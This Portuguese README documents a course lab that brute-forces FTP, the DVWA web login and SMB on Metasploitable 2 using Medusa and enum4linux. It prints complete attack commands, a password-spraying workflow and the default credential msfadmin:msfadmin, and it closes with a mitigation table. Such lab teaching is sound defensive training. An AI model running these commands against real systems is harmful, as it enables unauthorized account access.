# 🔐 Laboratório de Força Bruta com Medusa e Kali Linux

Projeto prático desenvolvido como desafio de código da **DIO (Digital Innovation One)**, com o objetivo de simular ataques de força bruta em ambiente controlado, utilizando **Kali Linux** e a ferramenta **Medusa** contra máquinas intencionalmente vulneráveis (**Metasploitable 2** e **DVWA**).

> ⚠️ **Aviso legal e ético:** todos os testes descritos aqui foram realizados **exclusivamente em um ambiente de laboratório isolado** (rede host-only, sem acesso à internet ou a redes de terceiros), usando máquinas virtuais criadas especificamente para fins educacionais de segurança ofensiva. **Nunca execute essas técnicas contra sistemas, redes ou contas que não sejam de sua propriedade ou para os quais você não tenha autorização explícita.** Força bruta não autorizada contra sistemas de terceiros é crime.

---

## 📌 Objetivo do projeto

Compreender, na prática, como funcionam ataques de força bruta contra diferentes serviços (FTP, formulário web e SMB), utilizando o Medusa como ferramenta de auditoria, e documentar todo o processo — comandos, wordlists, evidências e, principalmente, **recomendações de mitigação** para quem administra esses serviços.

## 🧠 O que foi aprendido

- Diferença entre **brute force tradicional** (muitas senhas por usuário) e **password spraying** (poucas senhas contra muitos usuários, para evitar lockout de conta);
- Como o Medusa estrutura ataques modulares (`-M ftp`, `-M web-form`, `-M smbnt`, etc.);
- Como o DVWA e o Metasploitable2 servem como ambientes seguros e legais para prática de pentest;
- A importância de medidas simples (rate limiting, MFA, lockout de conta, senhas fortes) para mitigar esse tipo de ataque;
- Como documentar um teste de segurança de forma clara, reprodutível e ética.

---

## 🖥️ Ambiente de laboratório

| Máquina        | Papel              | Software                          | IP (rede host-only) |
|----------------|--------------------|------------------------------------|----------------------|
| Kali Linux     | Atacante            | Medusa, Nmap, enum4linux           | `192.168.56.101`     |
| Metasploitable 2 | Alvo vulnerável   | vsftpd, DVWA, Samba (SMB)          | `192.168.56.102`     |

**Configuração de rede:** ambas as VMs foram configuradas no VirtualBox com um adaptador de **rede interna/host-only** (`vboxnet0`), garantindo que o tráfego de ataque nunca saísse para a internet ou para a rede do host real.

Passos gerais de setup:
1. Importar as VMs Kali Linux e Metasploitable 2 no VirtualBox.
2. Criar uma rede host-only em *File > Host Network Manager*.
3. Configurar o adaptador de rede de ambas as VMs para "Host-only Adapter" (ou "Rede Interna"), usando a mesma rede.
4. Confirmar conectividade com `ping` entre as duas VMs.
5. No Metasploitable2, iniciar o DVWA (geralmente já vem com Apache/MySQL configurados) e ajustar o nível de segurança para "low" em `DVWA Security`.

---

## 🧪 Cenários de ataque simulados

### 1️⃣ Força bruta em FTP (vsftpd)

Reconhecimento do serviço e ataque de dicionário contra o FTP do Metasploitable2.

```bash
# Reconhecimento
nmap -p 21 -sV 192.168.56.102

# Ataque com Medusa
medusa -h 192.168.56.102 \
  -U wordlists/usernames.txt \
  -P wordlists/passwords.txt \
  -M ftp \
  -t 5 \
  -O resultados_ftp.txt
```

Script completo: [`scripts/ftp_bruteforce.sh`](scripts/ftp_bruteforce.sh)

**Resultado esperado:** o Medusa testa cada combinação usuário/senha da wordlist e reporta qualquer credencial válida encontrada (por exemplo, `msfadmin:msfadmin`, a credencial padrão e intencionalmente fraca do Metasploitable2).

---

### 2️⃣ Automação de tentativas no formulário de login do DVWA (web-form)

Ataque HTTP contra o formulário de login do DVWA usando o módulo `web-form` do Medusa.

```bash
medusa -h 192.168.56.102 \
  -U wordlists/usernames.txt \
  -P wordlists/passwords.txt \
  -M web-form \
  -m FORM:'/dvwa/login.php' \
  -m DENY-SIGNAL:'login failed' \
  -m FORM-DATA:'username=&password=&Login=Login&user_token=SEU_TOKEN_AQUI' \
  -T 10 -t 5 \
  -O resultados_dvwa.txt
```

Script completo: [`scripts/dvwa_login_module_notes.sh`](scripts/dvwa_login_module_notes.sh)

**Observação importante:** o DVWA usa um token anti-CSRF (`user_token`) que muda a cada carregamento da página, então esse ataque exige capturar um token/cookie de sessão válido antes de iniciar o Medusa — isso também demonstra, na prática, como proteções anti-CSRF dificultam a automação de ataques.

---

### 3️⃣ Password spraying em SMB com enumeração de usuários

Primeiro enumeramos usuários via SMB (null session / RID cycling), depois aplicamos **password spraying** (poucas senhas comuns contra muitos usuários) para reduzir o risco de bloqueio de conta.

```bash
# Enumeração de usuários
enum4linux -U 192.168.56.102

# Password spraying
medusa -h 192.168.56.102 \
  -U smb_users.txt \
  -P spray_passwords.txt \
  -M smbnt \
  -t 3 \
  -O resultados_smb.txt
```

Script completo: [`scripts/smb_password_spray.sh`](scripts/smb_password_spray.sh)

---

## 📁 Estrutura do repositório

```
medusa-bruteforce-lab/
├── README.md
├── wordlists/
│   ├── usernames.txt        # Lista de usuários de teste
│   └── passwords.txt        # Lista de senhas comuns/fracas
├── scripts/
│   ├── ftp_bruteforce.sh
│   ├── dvwa_login_module_notes.sh
│   └── smb_password_spray.sh
└── images/
    └── (capturas de tela do laboratório)
```

---

## 🛡️ Recomendações de mitigação

| Vulnerabilidade observada              | Recomendação de mitigação                                              |
|-----------------------------------------|--------------------------------------------------------------------------|
| Credenciais padrão/fracas (FTP, SMB)     | Forçar troca de senha no primeiro acesso; política de senha forte       |
| Ausência de limite de tentativas         | Implementar rate limiting e bloqueio temporário após N tentativas falhas|
| Ausência de MFA                          | Habilitar autenticação multifator sempre que possível                   |
| Formulário web sem proteção anti-automação | CAPTCHA, tokens CSRF válidos por sessão, detecção de automação (WAF)  |
| Enumeração de usuários via SMB (null session) | Desabilitar sessões nulas/anônimas no Samba; restringir enumeração RID|
| Falta de monitoramento                   | Logging centralizado + alertas para múltiplas tentativas de login falhas|
| Serviços desnecessários expostos         | Hardening: desabilitar serviços não utilizados, segmentar rede           |

---

## 🔧 Ferramentas utilizadas

- [Kali Linux](https://www.kali.org/) — distribuição para testes de segurança
- [Medusa](https://github.com/jmk-foofus/medusa) — ferramenta de força bruta modular
- [Metasploitable 2](https://docs.rapid7.com/metasploit/metasploitable-2/) — máquina intencionalmente vulnerável
- [DVWA](https://github.com/digininja/DVWA) — aplicação web vulnerável para prática
- [Nmap](https://nmap.org/book/man.html) — reconhecimento de portas/serviços
- enum4linux — enumeração de informações via SMB

---

## 📚 Referências

- Documentação oficial do Medusa
- Documentação oficial do DVWA
- Documentação oficial do Nmap
- Material de aula da DIO: *Criando um Ataque Brute Force de senhas com Medusa e Kali Linux*

---

## ✍️ Autor

Projeto desenvolvido por **[Seu Nome Aqui]** como parte do desafio de projeto da trilha de Segurança da DIO.

📅 Dezembro de 2026
